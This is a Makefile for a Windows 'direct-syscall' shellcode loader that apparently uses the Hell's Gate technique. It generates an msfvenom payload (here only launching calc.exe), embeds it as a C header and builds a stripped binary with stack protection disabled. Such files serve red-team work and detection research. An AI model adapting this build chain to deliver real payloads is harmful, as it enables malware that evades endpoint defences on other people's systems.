# ===========================================================================
# Makefile — direct-syscall loader (mingw-w64, x64)
# ---------------------------------------------------------------------------
#   make            build sample1.exe (generates payload.h if missing)
#   make payload    msfvenom -> payload.bin -> payload.h
#   make clean      remove objects, binary, generated header
#   make asm        dumped bytes of the patched stubs (objdump)
#
# Tools expected on PATH: x86_64-w64-mingw32-gcc, x86_64-w64-mingw32-as,
#                         x86_64-w64-mingw32-objdump, python3, msfvenom
# ===========================================================================

TARGET   := sample1.exe
CC       := x86_64-w64-mingw32-gcc
AS       := x86_64-w64-mingw32-gcc
OBJDUMP  := x86_64-w64-mingw32-objdump
MSFVENOM := msfvenom
PYTHON   := python3

CFLAGS   := -O2 -Wall -Wextra -Wno-unused-function \
            -fno-stack-protector -fno-asynchronous-unwind-tables \
            -D_WIN32_WINNT=0x0601
LDFLAGS  := -s -Wl,--subsystem,console -Wl,--no-insert-timestamp
LDLIBS   := -lkernel32

SRCS     := loader.c
OBJS     := $(SRCS:.c=.o) syscalls.o

PAYLOAD_CMD := -a x64 --platform windows -p windows/x64/exec CMD=calc.exe
PAYLOAD_BIN := payload.bin
PAYLOAD_HDR := payload.h

.PHONY: all payload clean asm

all: $(TARGET)

# ---- payload generation chain: raw bin -> C header ----------------------
$(PAYLOAD_BIN):
	$(MSFVENOM) $(PAYLOAD_CMD) -f raw -o $@

$(PAYLOAD_HDR): $(PAYLOAD_BIN) mkpayload.py
	$(PYTHON) mkpayload.py $< $@

payload: $(PAYLOAD_HDR)

# ---- build --------------------------------------------------------------
$(TARGET): $(OBJS)
	$(CC) $(LDFLAGS) -o $@ $^ $(LDLIBS)

loader.o: loader.c hellsgate.h $(PAYLOAD_HDR)
	$(CC) $(CFLAGS) -c -o $@ $<

syscalls.o: syscalls.asm
	$(AS) -c -x assembler-with-cpp -o $@ $<

# ---- helpers ------------------------------------------------------------
asm: syscalls.o
	$(OBJDUMP) -d -M intel $<

clean:
	rm -f $(OBJS) $(TARGET) $(PAYLOAD_HDR) $(PAYLOAD_BIN)
